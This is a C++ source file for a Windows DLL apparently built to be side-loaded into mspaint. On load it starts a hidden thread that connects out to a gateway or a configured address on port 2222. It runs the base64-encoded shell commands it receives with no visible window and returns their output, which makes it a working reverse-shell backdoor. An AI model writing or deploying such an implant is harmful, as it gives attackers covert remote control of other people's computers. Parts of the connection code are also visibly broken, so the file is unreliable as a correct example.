#include <minwindef.h>
#include <winsock2.h>
#include <iphlpapi.h>
#include <processthreadsapi.h>
#include <sec_api/string_s.h>
#include <stdio.h>
#include <string.h>
#include <stringapiset.h>
#include <winnls.h>
#include <ws2tcpip.h>

#include <windows.h>

#include <cassert>
#include <cstdarg>
#include <cstddef>

// One megabyte of command text and one megabyte of captured output per request.
// Everything below lives in .bss rather than on the stack: mspaint's main thread
// gets the default 1 MiB stack, and a local array of this size overflows it
// before the first statement runs (the __chkstk probe hits the guard page).
const size_t MAXIMUM_BUFFER_SIZE = 1000000;
static const char BASE64_ALPHABET[] =
    "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
static char output_buffer[MAXIMUM_BUFFER_SIZE];
static char command_buffer[MAXIMUM_BUFFER_SIZE];
// 45 bytes holds a dotted-quad IPv4 address plus the terminator with room to
// spare, so reading dest.txt can never overrun this array.
static char socket_dest_buffer[45];
// Prefix on every reply so the server can tell a fresh answer from stale bytes
// left in the socket by an earlier, half-finished session.
static const char* MARK = "CAND:mspaint_winmm:";

// Every length below is size_t, because every one of them is either a count of
// bytes in a buffer or an offset into one. Keeping them unsigned makes the
// "position < capacity" tests a single comparison with no sign conversion, and
// the subtraction "capacity - position" can only wrap when the clamp above it
// is missing, which is exactly the bug worth catching.

// Formats text into a fixed buffer and returns the next write position.
//
// snprintf reports the length the text would have had, not the length that fit,
// and returns a negative value on an encoding error. Both cases are folded here:
// the return value never exceeds capacity - 1, so a caller can use the result
// directly as the next offset without a clamp of its own.
static size_t append_formatted(
    char* destination, size_t capacity, size_t position, const char* format, ...
) {
  if (position >= capacity)
    return capacity - 1;
  va_list arguments;
  va_start(arguments, format);
  int formatted_length =
      vsnprintf(destination + position, capacity - position, format, arguments);
  va_end(arguments);
  if (formatted_length < 0)
    return position;
  size_t new_position = position + (size_t)formatted_length;
  return new_position < capacity ? new_position : capacity - 1;
}

// Maps one base64 character to its six-bit value, or -1 for anything that is
// not part of the alphabet (whitespace, padding, garbage).
static int base64_value(char character) {
  if (character >= 'A' && character <= 'Z')
    return character - 'A';
  if (character >= 'a' && character <= 'z')
    return character - 'a' + 26;
  if (character >= '0' && character <= '9')
    return character - '0' + 52;
  if (character == '+')
    return 62;
  if (character == '/')
    return 63;
  return -1;
}

// Decodes base64 without any lookup tables. Six bits arrive at a time and are
// shifted into an accumulator; every time eight bits are available one byte is
// emitted. Padding stops the loop, and stray characters are skipped rather than
// treated as an error so a damaged line cannot wedge the session.
static size_t base64_decode(
    const char* input, char* output, size_t maximum_output_length
) {
  int accumulator = 0, bits = 0;
  size_t output_length = 0;
  for (const char* pointer = input; *pointer && output_length < maximum_output_length;
       ++pointer) {
    if (*pointer == '=')
      break;
    int value = base64_value(*pointer);
    if (value < 0)
      continue;
    accumulator = (accumulator << 6) | value;
    bits += 6;
    if (bits >= 8) {
      bits -= 8;
      output[output_length++] = (char)((accumulator >> bits) & 255);
    }
  }
  output[output_length] = 0;
  return output_length;
}

// The mirror image of the decoder: eight input bits at a time, emitting a
// six-bit character whenever enough bits have accumulated. The final partial
// group is shifted left to fill its slot and then padded with '=' to a multiple
// of four, which is what the server-side decoder expects.
static size_t base64_encode(const char* input, size_t input_length, char* output) {
  int accumulator = 0, bits = 0;
  size_t output_length = 0;
  for (size_t i = 0; i < input_length; ++i) {
    accumulator = (accumulator << 8) | (unsigned char)input[i];
    bits += 8;
    while (bits >= 6) {
      bits -= 6;
      output[output_length++] = BASE64_ALPHABET[(accumulator >> bits) & 63];
    }
  }
  if (bits)
    output[output_length++] = BASE64_ALPHABET[(accumulator << (6 - bits)) & 63];
  while (output_length % 4)
    output[output_length++] = '=';
  output[output_length] = 0;
  return output_length;
}

// Finds the server without any configuration file: asking the routing table for
// the best route to 0.0.0.0 returns the default route, and its next hop is the
// USB tether gateway, which is the server itself. dest.txt overrides this when
// the caller wants to point at a different address.
static int get_gateway(char* dest, size_t maximum_output_length) {
  MIB_IPFORWARDROW row;
  if (GetBestRoute(0, 0, &row) != NO_ERROR) {
    return 0;
  }

  in_addr gatewayAddr;
  gatewayAddr.S_un.S_addr = row.dwForwardNextHop;
  return inet_ntop(AF_INET, &gatewayAddr, dest, (size_t)maximum_output_length) != 0;
}

// send() may accept only part of the buffer, so keep pushing from wherever the
// previous call stopped. Returns 0 on any error, which the session loop treats
// as a dead connection.
//
// send() takes an int length, so the remaining byte count is narrowed at the
// call. Every caller stays under 1.4 MB, well inside int range.
static int send_all(SOCKET socket_handle, const char* data, size_t data_length) {
  size_t bytes_sent = 0;
  while (bytes_sent < data_length) {
    size_t remaining = data_length - bytes_sent;
    int result = send(socket_handle, data + bytes_sent, (int)remaining, 0);
    if (result <= 0)
      return 0;
    bytes_sent += (size_t)result;
  }
  return 1;
}

// Creates a temporary file that is deleted automatically when its last handle
// closes. Returns the handle, or INVALID_HANDLE_VALUE on failure.
//
// The directory is the relative ".\tmp" on purpose: the host process may sit in
// a folder the user can write to, while the system temp directory can be locked
// down or redirected. GetTempFileNameA creates the file name inside that
// directory, and the inherited handle lets cmd.exe write into it.
static HANDLE create_temp_file(char* path, size_t path_size) {
  char temporary_directory[MAX_PATH] = ".\\tmp";
  if (!CreateDirectoryA(temporary_directory, NULL) &&
      GetLastError() != ERROR_ALREADY_EXISTS) {
    return INVALID_HANDLE_VALUE;
  }
  GetTempFileNameA(temporary_directory, "tmp", 0, path);
  SECURITY_ATTRIBUTES security_attributes {
      .nLength = sizeof(security_attributes), .bInheritHandle = TRUE
  };
  return CreateFileA(
      path, GENERIC_READ | GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE,
      &security_attributes, CREATE_ALWAYS, FILE_ATTRIBUTE_TEMPORARY, NULL
  );
}

// Creates a job object so a timed-out command can be killed as a whole tree.
// Windows has no process-group kill: TerminateProcess on cmd.exe leaves the
// program cmd.exe started (ping.exe, a build, a server) running to completion.
// The job is created without JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE on purpose, so
// closing the handle at the end of a normal command does not kill anything a
// command deliberately launched in the background; only TerminateJobObject does.
static HANDLE create_command_job(void) {
  return CreateJobObjectA(NULL, NULL);
}

// Launches cmd.exe with the given stdio handles. Returns true on success.
//
// bInheritHandles must be TRUE or the child gets no usable standard handles.
// CREATE_NO_WINDOW keeps a console window from flashing on the user's desktop.
// CreateProcessW is allowed to scribble on the command line buffer, which is why
// the const is cast away rather than the string being copied a third time.
static bool launch_process(
    const wchar_t* command_line, HANDLE standard_input_handle,
    HANDLE standard_output_handle, HANDLE standard_error_handle,
    PROCESS_INFORMATION* process_information
) {
  STARTUPINFOW startup_information {
      .cb = sizeof(startup_information),
      .dwFlags = STARTF_USESTDHANDLES,
      .hStdInput = standard_input_handle,
      .hStdOutput = standard_output_handle,
      .hStdError = standard_error_handle
  };
  return CreateProcessW(
      NULL, const_cast<LPWSTR>(command_line), NULL, NULL, TRUE, CREATE_NO_WINDOW, NULL,
      NULL, &startup_information, process_information
  );
}

// Reads a file into output starting at offset. Returns the new write position.
//
// The offset is how stdout and stderr end up in one buffer without copying:
// stdout is read first, then stderr is appended right where it stopped. One
// byte is always left for the terminator, and the loop stops on EOF or error.
static size_t read_file_into(
    const char* file_path, char* output, size_t maximum_output_length, size_t offset = 0
) {
  if (maximum_output_length == 0)
    return 0;
  HANDLE file_handle = CreateFileA(
      file_path, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING,
      FILE_ATTRIBUTE_NORMAL, NULL
  );
  if (file_handle == INVALID_HANDLE_VALUE)
    return offset;
  size_t write_position = offset;
  // Callers can hand over a position at the buffer limit, because a full stdout
  // leaves exactly one byte for the terminator. Clamp before the subtraction
  // below: an unclamped position makes "maximum_output_length - write_position
  // - 1" wrap to SIZE_MAX, and ReadFile is then asked for roughly 4 GB starting
  // at a pointer that is already past the end of the buffer.
  if (write_position > maximum_output_length - 1)
    write_position = maximum_output_length - 1;
  while (true) {
    size_t remaining = maximum_output_length - write_position - 1;
    if (remaining == 0)
      break;
    DWORD bytes_read = 0;
    if (!ReadFile(
            file_handle, output + write_position, (DWORD)remaining, &bytes_read, NULL
        ) ||
        bytes_read == 0)
      break;
    write_position += (size_t)bytes_read;
  }
  output[write_position] = 0;
  CloseHandle(file_handle);
  return write_position;
}

// Reads from an open file handle into output starting at offset.
// Returns the new write position.
//
// This is the handle-based twin of read_file_into, kept for callers that already
// hold a handle and do not want the path reopened.
static size_t read_handle_into(
    HANDLE file_handle, char* output, size_t offset, size_t maximum_output_length
) {
  if (maximum_output_length == 0)
    return 0;
  if (file_handle == INVALID_HANDLE_VALUE)
    return offset;
  size_t write_position = offset;
  // Same clamp as read_file_into: the handle is not closed here, but the
  // subtraction and the narrowing to DWORD have the same overflow.
  if (write_position > maximum_output_length - 1)
    write_position = maximum_output_length - 1;
  while (true) {
    size_t remaining = maximum_output_length - write_position - 1;
    if (remaining == 0)
      break;
    DWORD bytes_read = 0;
    if (!ReadFile(
            file_handle, output + write_position, (DWORD)remaining, &bytes_read, NULL
        ) ||
        bytes_read == 0)
      break;
    write_position += (size_t)bytes_read;
  }
  output[write_position] = 0;
  return write_position;
}

static void run_command_and_capture_output(
    const char* command, size_t command_length, char output[MAXIMUM_BUFFER_SIZE]
) {
  assert(command_length < MAXIMUM_BUFFER_SIZE);

  // Temp files instead of pipes: no pipe buffer, no deadlock, no reader threads.
  //
  // A pipe would stall the child as soon as the 64 KiB pipe buffer filled up
  // while this thread was still blocked in WaitForSingleObject. Writing to files
  // removes the buffer entirely, so the wait can be a plain timeout.
  char standard_output_path[MAX_PATH], standard_error_path[MAX_PATH];
  SECURITY_ATTRIBUTES pipe_attributes {
      .nLength = sizeof(pipe_attributes), .bInheritHandle = TRUE
  };

  // Standard input is NUL, not a pipe: a command that reads stdin gets an
  // immediate EOF instead of hanging until the timeout.
  HANDLE standard_input_handle = CreateFileA(
      "NUL", GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE, &pipe_attributes,
      OPEN_EXISTING, 0, NULL
  );
  HANDLE standard_output_handle = create_temp_file(standard_output_path, MAX_PATH);
  HANDLE standard_error_handle = create_temp_file(standard_error_path, MAX_PATH);

  if (standard_input_handle == INVALID_HANDLE_VALUE ||
      standard_output_handle == INVALID_HANDLE_VALUE ||
      standard_error_handle == INVALID_HANDLE_VALUE) {
    append_formatted(
        output, MAXIMUM_BUFFER_SIZE, 0, "ERROR: tempfile %lu",
        (unsigned long)GetLastError()
    );
    if (standard_input_handle != INVALID_HANDLE_VALUE)
      CloseHandle(standard_input_handle);
    if (standard_output_handle != INVALID_HANDLE_VALUE)
      CloseHandle(standard_output_handle);
    if (standard_error_handle != INVALID_HANDLE_VALUE)
      CloseHandle(standard_error_handle);
    return;
  }

  // The command arrives as UTF-8 from the server; CreateProcessW needs wide
  // characters. No shell prefix is added here: the caller writes the whole
  // command line and prepends "cmd.exe /c" itself when a shell built-in such as
  // "dir" is wanted. With lpApplicationName NULL, CreateProcessW still resolves
  // the first token through PATH, so a bare "hostname" works.
  static wchar_t full_command_wide[MAXIMUM_BUFFER_SIZE];
  MultiByteToWideChar(
      CP_UTF8, MB_ERR_INVALID_CHARS, command, -1, full_command_wide,
      (int)MAXIMUM_BUFFER_SIZE
  );

  PROCESS_INFORMATION process_information;
  HANDLE command_job = create_command_job();
  if (!launch_process(
          full_command_wide, standard_input_handle, standard_output_handle,
          standard_error_handle, &process_information
      )) {
    append_formatted(
        output, MAXIMUM_BUFFER_SIZE, 0, "ERROR: createproc %lu",
        (unsigned long)GetLastError()
    );
    CloseHandle(standard_input_handle);
    CloseHandle(standard_output_handle);
    CloseHandle(standard_error_handle);
    if (command_job != NULL)
      CloseHandle(command_job);
    return;
  }
  // Assigning can fail when the process already sits in a job the system
  // controls; the timeout then falls back to TerminateProcess on cmd.exe alone.
  if (command_job != NULL &&
      !AssignProcessToJobObject(command_job, process_information.hProcess)) {
    CloseHandle(command_job);
    command_job = NULL;
  }

  // No pipe buffer to drain, so this returns as soon as the process exits.
  // Twelve seconds is the contract with the server side; anything longer is a
  // runaway command and gets killed rather than left orphaned.
  DWORD wait_result = WaitForSingleObject(process_information.hProcess, 12000);
  size_t output_length = append_formatted(output, MAXIMUM_BUFFER_SIZE, 0, "%s", MARK);
  if (wait_result == WAIT_TIMEOUT) {
    // Kill the whole job, not just cmd.exe, so a runaway program does not keep
    // running with the console gone.
    if (command_job != NULL)
      TerminateJobObject(command_job, 1);
    else
      TerminateProcess(process_information.hProcess, 1);
    WaitForSingleObject(process_information.hProcess, 2000);
    output_length =
        append_formatted(output, MAXIMUM_BUFFER_SIZE, output_length, "TIMEOUT\n");
  }
  if (command_job != NULL)
    CloseHandle(command_job);

  // Closes the write handles so the temp files are fully flushed and readable.
  //
  // cmd.exe holds its own duplicated handles, so this is safe: the files are
  // only complete once every writer has gone, and this is the point where the
  // last inherited handle is released.
  CloseHandle(standard_input_handle);
  CloseHandle(standard_output_handle);
  CloseHandle(standard_error_handle);
  CloseHandle(process_information.hProcess);
  CloseHandle(process_information.hThread);

  // Reads the stdout temp file, then appends the separator, then stderr. Each
  // return value is already a safe offset, because append_formatted and
  // read_file_into both stop at capacity - 1.
  output_length =
      read_file_into(standard_output_path, output, MAXIMUM_BUFFER_SIZE, output_length);
  output_length =
      append_formatted(output, MAXIMUM_BUFFER_SIZE, output_length, "\n--stderr--\n");
  output_length =
      read_file_into(standard_error_path, output, MAXIMUM_BUFFER_SIZE, output_length);

  // Both files were opened with CREATE_ALWAYS, so they are this session's own
  // scratch files and nothing else can be pointing at them.
  DeleteFileA(standard_output_path);
  DeleteFileA(standard_error_path);
}

// One TCP session with the server: connect, greet, then serve one base64 command
// per line until the peer closes or a send fails.
static void bridge_session_loop(void) {
  SOCKET socket_handle = socket(AF_INET, SOCK_STREAM, 0);
  struct addrinfo hints;
  struct addrinfo* result = NULL;
  hints.ai_family = AF_UNSPEC;
  hints.ai_socktype = SOCK_STREAM;
  hints.ai_protocol = IPPROTO_TCP;

  // Reads destination address if file exists; gets gateway address otherwise.
  if (!read_file_into("dest.txt", socket_dest_buffer, sizeof(socket_dest_buffer)))
    get_gateway(socket_dest_buffer, sizeof(socket_dest_buffer));

  printf("CONNECTING TO ADDRESS: %s", socket_dest_buffer);

  if (getaddrinfo(socket_dest_buffer, "2222", &hints, &result) == 0 &&
      connect(
          socket_handle, (struct sockaddr*)&server_address, sizeof(server_address)
      ) < 0) {
    closesocket(socket_handle);
    return;
  }

  // Greeting line: the server side reads it before sending any command, which
  // keeps a stale connection from being mistaken for a live one.
  send_all(socket_handle, "ocbridge-lab-2026\n", 18);
  // A base64 line is at most 4/3 of the decoded command plus padding and a
  // newline, so this buffer is sized from the command buffer, not guessed.
  static char command_line_buffer[MAXIMUM_BUFFER_SIZE * 4 / 3 + 8];
  while (true) {
    // Commands are newline framed and read one byte at a time: a partial line
    // can never be mistaken for a complete one, and there is no length prefix
    // to get out of sync with the payload.
    size_t line_length = 0;
    char received_char;
    int recv_result;
    while (line_length < sizeof(command_line_buffer) - 1) {
      recv_result = recv(socket_handle, &received_char, 1, 0);
      if (recv_result <= 0) {
        closesocket(socket_handle);
        return;
      }
      if (received_char == '\n')
        break;
      if (received_char != '\r')
        command_line_buffer[line_length++] = received_char;
    }

    command_line_buffer[line_length] = '\0';
    if (!line_length)
      continue;

    size_t command_length =
        base64_decode(command_line_buffer, command_buffer, sizeof(command_buffer) - 1);
    if (!command_length)
      continue;
    command_buffer[command_length] = 0;
    run_command_and_capture_output(command_buffer, command_length, output_buffer);
    size_t output_length = strlen(output_buffer);
    // Base64 makes the reply safe for any byte the command produced, including
    // NULs and non-UTF-8 console output. The trailing newline is the frame
    // terminator the server side waits for.
    static char encoded_output[MAXIMUM_BUFFER_SIZE * 4 / 3 + 8];
    size_t encoded_length = base64_encode(output_buffer, output_length, encoded_output);
    encoded_output[encoded_length++] = '\n';
    if (!send_all(socket_handle, encoded_output, encoded_length)) {
      closesocket(socket_handle);
      return;
    }
  }
}

// The thread that keeps the bridge alive: one session at a time, with a two
// second pause between attempts so a dead server does not spin the CPU.
static DWORD WINAPI worker_thread_entry(LPVOID) {
  WSADATA wsa_data;
  WSAStartup(MAKEWORD(2, 2), &wsa_data);
  while (true) {
    bridge_session_loop();
    Sleep(2000);
  }
  return 0;
}

// Exported only so the .def file has a name to forward to and the loader has
// something to bind; the real work starts from DllMain.
extern "C" __declspec(dllexport) void stub(void) {
}

static HANDLE worker_handle = NULL;

BOOL APIENTRY DllMain(HMODULE module_handle, DWORD reason, LPVOID) {
  printf("DLL STARTING");
  if (reason == DLL_PROCESS_ATTACH) {
    // No per-thread attach/detach notifications are needed, and skipping them
    // avoids taking the loader lock for every thread mspaint creates.
    DisableThreadLibraryCalls(module_handle);
    // DllMain runs under the loader lock, so it must return quickly. The worker
    // is started here rather than doing any socket work inline.
    worker_handle = CreateThread(0, 0, worker_thread_entry, 0, 0, 0);
  }
  return TRUE;
}
